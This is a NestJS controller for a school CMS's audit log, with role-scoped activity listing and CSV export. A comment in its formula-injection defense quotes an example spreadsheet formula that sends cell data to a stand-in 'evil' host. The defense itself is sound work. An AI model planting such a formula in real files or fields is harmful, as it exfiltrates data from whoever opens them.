import { Controller, Get, Query, Request, Res, UseGuards } from '@nestjs/common';
import type { Response } from 'express';
import { PrismaService } from '../prisma/prisma.service';
import { JwtAuthGuard } from '../auth/jwt-auth.guard';
import { RbacGuard } from '../auth/rbac.guard';
import { RequireRoles } from '../auth/roles.decorator';
import { AppRole } from '@cms/database';
import {
  ACTIVITY_ROW_SELECT,
  customerActivityWhere,
  toActivityItems,
  type ActivityRow,
} from './customer-activity-feed';

const ADMIN_ROLES = [AppRole.SUPER_ADMIN, AppRole.DISTRICT_ADMIN, AppRole.SCHOOL_ADMIN] as const;

/** How many rows the dashboard card reads (it groups a publish into one line). */
const RECENT_ACTIVITY_TAKE = 40;

/**
 * Which log a request reads (2026-10-24, owner: "keep the dashboard to only
 * app activity, not backend activity").
 *
 *   'activity' — the customer-facing allowlist (`@cms/api-types`
 *                CUSTOMER_ACTIVITY), written by a person. What every customer
 *                role reads, whatever it asks for.
 *   'all'      — the raw trail: every action, every machine row. SUPER_ADMIN
 *                only, and only when asked for (`?view=all`) — or, for the
 *                owner's existing callers that never pass a view, by default,
 *                so nothing they read today changes.
 *
 * Nothing is deleted either way; the raw rows stay in the table.
 */
export type AuditView = 'activity' | 'all';

export function resolveAuditView(req: any, requested?: string): AuditView {
  const isSuper = req?.user?.role === AppRole.SUPER_ADMIN;
  if (!isSuper) return 'activity';
  return requested === 'activity' ? 'activity' : 'all';
}

function parseDate(value: string | undefined): Date | undefined {
  if (!value) return undefined;
  const d = new Date(value);
  return Number.isNaN(d.getTime()) ? undefined : d;
}

function clampInt(value: string | undefined, def: number, min: number, max: number): number {
  if (!value) return def;
  const n = parseInt(value, 10);
  if (Number.isNaN(n)) return def;
  return Math.min(Math.max(n, min), max);
}

export function csvEscape(v: unknown): string {
  if (v === null || v === undefined) return '';
  let s = String(v);
  // CSV formula-injection defense (2026-05-23 launch audit P1):
  // Excel / Numbers / LibreOffice / Google Sheets all interpret a
  // cell starting with `=`, `+`, `-`, `@`, TAB, or CR as a formula.
  // AuditLog `details` JSON can carry user-controlled strings (asset
  // names, playlist names, emails); without prefixing, an admin
  // double-clicking audit-2026-05-23.csv could trigger
  //   =HYPERLINK("https://evil/exfil?d=" & A1)
  // and exfiltrate data. Prefix with a tab so the formula doesn't
  // evaluate but the visible value is still readable. OWASP CSV
  // Injection cheatsheet, same defense Google Sheets uses on import.
  if (/^[=+\-@\t\r]/.test(s)) {
    s = `\t${s}`;
  }
  if (/[",\n\r]/.test(s)) return `"${s.replace(/"/g, '""')}"`;
  return s;
}

/** The audit CSV export returns at most this many rows, newest first. When a
 *  filter matches more, the response says so (`X-Export-Truncated: 1`) and
 *  the Activity page tells the customer to narrow the dates. The web page
 *  mirrors this number (apps/web/src/app/[schoolId]/audit/page.tsx). */
export const AUDIT_EXPORT_MAX_ROWS = 10000;

/** A filter as the export's own audit row keeps it: short text, or left out. */
function filterText(value: unknown): string | undefined {
  return typeof value === 'string' && value ? value.slice(0, 120) : undefined;
}

@Controller('api/v1/audit')
@UseGuards(JwtAuthGuard, RbacGuard)
export class AuditController {
  constructor(private readonly prisma: PrismaService) {}

  /**
   * The dashboard's "Recent activity" card — customer activity only, for
   * EVERY role including SUPER_ADMIN (it is a customer-facing surface; the
   * owner reads the raw trail on the Activity page's "All events" view).
   *
   * 2026-10-24 — was a BLOCKLIST of device noise that two sweeps (2026-08-31)
   * kept extending and that still leaked every new backend action the day it
   * shipped: the owner's phone showed "Field Build Window Expire ·
   * field_build_window", "Ota Push Held · screen", "Player Field Apk Offer ·
   * screen". It is now the shared ALLOWLIST plus "a person did it"
   * (`customerActivityWhere`), and each row comes back with names resolved
   * (`toActivityItems`) so the card can say "Greg published “Lobby loop” to
   * Lobby TV" instead of "Schedule Created · schedule".
   */
  @Get('recent')
  @RequireRoles(...ADMIN_ROLES)
  async getRecentActivity(@Request() req: any) {
    const tenantId = req.user.tenantId;
    // Home card: routine sign-ins stay on the Activity page (`onHomeCard: false`).
    const where = customerActivityWhere({ tenantId }, undefined, undefined, { homeCard: true });
    const rows = (await this.prisma.client.auditLog.findMany({
      where: where as any,
      take: RECENT_ACTIVITY_TAKE,
      orderBy: { createdAt: 'desc' },
      select: ACTIVITY_ROW_SELECT,
    })) as ActivityRow[];
    return toActivityItems(this.prisma, rows);
  }

  @Get()
  @RequireRoles(...ADMIN_ROLES)
  async list(
    @Request() req: any,
    @Query('from') from?: string,
    @Query('to') to?: string,
    @Query('actorId') actorId?: string,
    @Query('action') action?: string,
    @Query('limit') limitStr?: string,
    @Query('offset') offsetStr?: string,
    // ACC-06 follow-up (2026-08-03) — "everything this key ever did". Declared
    // last so the existing positional call sites keep working.
    @Query('apiKeyId') apiKeyId?: string,
    // 2026-10-24 — 'activity' | 'all'; see `resolveAuditView`. Last, again,
    // so every positional caller keeps working.
    @Query('view') viewRaw?: string,
    // 2026-10-24 — one shelf of the customer allowlist (content, screens,
    // emergency, team, security, settings, …): the Activity page's chips.
    @Query('category') category?: string,
    // '1' — a district's log also lists the activity of the locations directly
    // below it. Asked for by the Activity page only; every other reader of
    // this route (Settings' drill log, …) stays one organisation. (The name
    // dates from when only alerts and drills were listed.)
    @Query('locationAlerts') locationAlerts?: string,
  ) {
    const tenantId = req.user.tenantId;
    const limit = clampInt(limitStr, 50, 1, 200);
    const offset = clampInt(offsetStr, 0, 0, 100000);
    const view = resolveAuditView(req, viewRaw);

    const base = this.buildWhere(tenantId, { from, to, actorId, action, apiKeyId });
    const locations = await this.locationsBelow(req, view, locationAlerts);
    const where =
      view === 'activity' ? customerActivityWhere(base, action, category, { locationIds: [...locations.keys()] }) : base;
    // An action customers never see: an empty page, not a query.
    if (!where) return { items: [], total: 0, limit, offset, view };

    const [rows, total] = await Promise.all([
      this.prisma.client.auditLog.findMany({
        where: where as any,
        take: limit,
        skip: offset,
        orderBy: { createdAt: 'desc' },
        include: { user: { select: { email: true, role: true, firstName: true, lastName: true, tenantId: true } } },
      }),
      this.prisma.client.auditLog.count({ where: where as any }),
    ]);

    if (view === 'all') return { items: rows, total, limit, offset, view };
    // Customer rows keep every column they always had (the Settings pages read
    // `details` and `user` off them) and gain the names and facts the Activity
    // page writes its sentences from. Additive: no existing reader changes.
    const activity = await toActivityItems(this.prisma, rows as unknown as ActivityRow[], locations);
    const items = (rows as any[]).map((row, i) => ({
      ...row,
      category: activity[i]?.category,
      actor: activity[i]?.actor,
      subject: activity[i]?.subject ?? null,
      target: activity[i]?.target ?? null,
      targetKey: activity[i]?.targetKey ?? null,
      facts: activity[i]?.facts ?? {},
      ...(activity[i]?.location ? { location: activity[i].location } : {}),
    }));
    return { items, total, limit, offset, view };
  }

  /**
   * The log as a CSV file. The export is itself an entry in the log
   * (AUDIT_LOG_EXPORTED): who took the copy, with which filters, how many rows,
   * and whether the row limit cut it. It is written before the file is sent, so
   * a file never leaves without one.
   */
  @Get('export')
  @RequireRoles(...ADMIN_ROLES)
  async exportCsv(
    @Request() req: any,
    @Res() res: Response,
    @Query('from') from?: string,
    @Query('to') to?: string,
    @Query('actorId') actorId?: string,
    @Query('action') action?: string,
    @Query('apiKeyId') apiKeyId?: string,
    @Query('view') viewRaw?: string,
    @Query('category') category?: string,
    @Query('locationAlerts') locationAlerts?: string,
  ) {
    const tenantId = req.user.tenantId;
    const base = this.buildWhere(tenantId, { from, to, actorId, action, apiKeyId });
    // The export is the same log the page shows: a customer exports their
    // activity, the owner exports the raw trail.
    const view = resolveAuditView(req, viewRaw);
    const locations = await this.locationsBelow(req, view, locationAlerts);
    const where =
      view === 'activity' ? customerActivityWhere(base, action, category, { locationIds: [...locations.keys()] }) : base;

    // Hard cap to protect memory in case the caller omits filters. One row
    // past the cap is read only to know whether the cap cut anything; the
    // file then says so in its response headers (and the Activity page tells
    // the customer) instead of looking complete.
    const fetched = where
      ? await this.prisma.client.auditLog.findMany({
          where: where as any,
          take: AUDIT_EXPORT_MAX_ROWS + 1,
          orderBy: { createdAt: 'desc' },
          include: { user: { select: { email: true, role: true } } },
        })
      : [];
    const truncated = fetched.length > AUDIT_EXPORT_MAX_ROWS;
    const items = truncated ? fetched.slice(0, AUDIT_EXPORT_MAX_ROWS) : fetched;

    // `apiKeyId` is appended rather than slotted next to the actor columns so
    // an existing consumer parsing this CSV by position keeps working.
    const header = ['timestamp', 'actorEmail', 'actorRole', 'action', 'targetType', 'targetId', 'details', 'apiKeyId'];
    // Last, and only when the file can hold rows of a location below: which one
    // (empty = the caller's own organisation).
    if (locations.size) header.push('location');
    const lines = [header.join(',')];
    for (const row of items) {
      lines.push(
        [
          row.createdAt.toISOString(),
          row.user?.email ?? '',
          row.user?.role ?? '',
          row.action,
          row.targetType,
          row.targetId ?? '',
          row.details ?? '',
          row.apiKeyId ?? '',
          ...(locations.size ? [locations.get(row.tenantId) ?? ''] : []),
        ]
          .map(csvEscape)
          .join(','),
      );
    }

    const csv = lines.join('\n');
    await this.prisma.client.auditLog.create({
      data: {
        tenantId,
        userId: req.user.id ?? null,
        action: 'AUDIT_LOG_EXPORTED',
        targetType: 'AuditLog',
        targetId: null,
        details: JSON.stringify({
          view,
          filters: {
            from: parseDate(from)?.toISOString(),
            to: parseDate(to)?.toISOString(),
            actorId: filterText(actorId),
            action: filterText(action),
            apiKeyId: filterText(apiKeyId),
            category: filterText(category),
            locationAlerts: locations.size ? true : undefined,
          },
          rows: items.length,
          truncated,
        }),
      },
    });
    res.setHeader('Content-Type', 'text/csv; charset=utf-8');
    res.setHeader('X-Export-Row-Limit', String(AUDIT_EXPORT_MAX_ROWS));
    res.setHeader('X-Export-Truncated', truncated ? '1' : '0');
    res.setHeader(
      'Content-Disposition',
      `attachment; filename="audit-${new Date().toISOString().slice(0, 10)}.csv"`,
    );
    res.send(csv);
  }

  /**
   * The organisations directly below the caller's (id → name) whose activity
   * this request may list: a district administrator's, when the request asks.
   * One read, whatever their number. Empty for everyone else, so their log
   * stays their own organisation's.
   */
  private async locationsBelow(req: any, view: AuditView, asked?: string): Promise<Map<string, string>> {
    const role = req.user.role;
    if (asked !== '1' || view !== 'activity' || !req.user.tenantId) return new Map();
    if (role !== AppRole.DISTRICT_ADMIN && role !== AppRole.SUPER_ADMIN) return new Map();
    const below = await this.prisma.client.tenant.findMany({
      where: { parentId: req.user.tenantId, archivedAt: null },
      select: { id: true, name: true },
    });
    return new Map(below.map((t) => [t.id, t.name]));
  }

  private buildWhere(
    tenantId: string,
    filters: { from?: string; to?: string; actorId?: string; action?: string; apiKeyId?: string },
  ) {
    const where: any = { tenantId };
    const fromDate = parseDate(filters.from);
    const toDate = parseDate(filters.to);
    if (fromDate || toDate) {
      where.createdAt = {};
      if (fromDate) where.createdAt.gte = fromDate;
      if (toDate) where.createdAt.lte = toDate;
    }
    if (filters.actorId) where.userId = filters.actorId;
    if (filters.action) where.action = filters.action;
    // Still scoped by tenantId above — a key id from another tenant simply
    // matches nothing rather than leaking that tenant's history.
    if (filters.apiKeyId) where.apiKeyId = filters.apiKeyId;
    return where;
  }
}
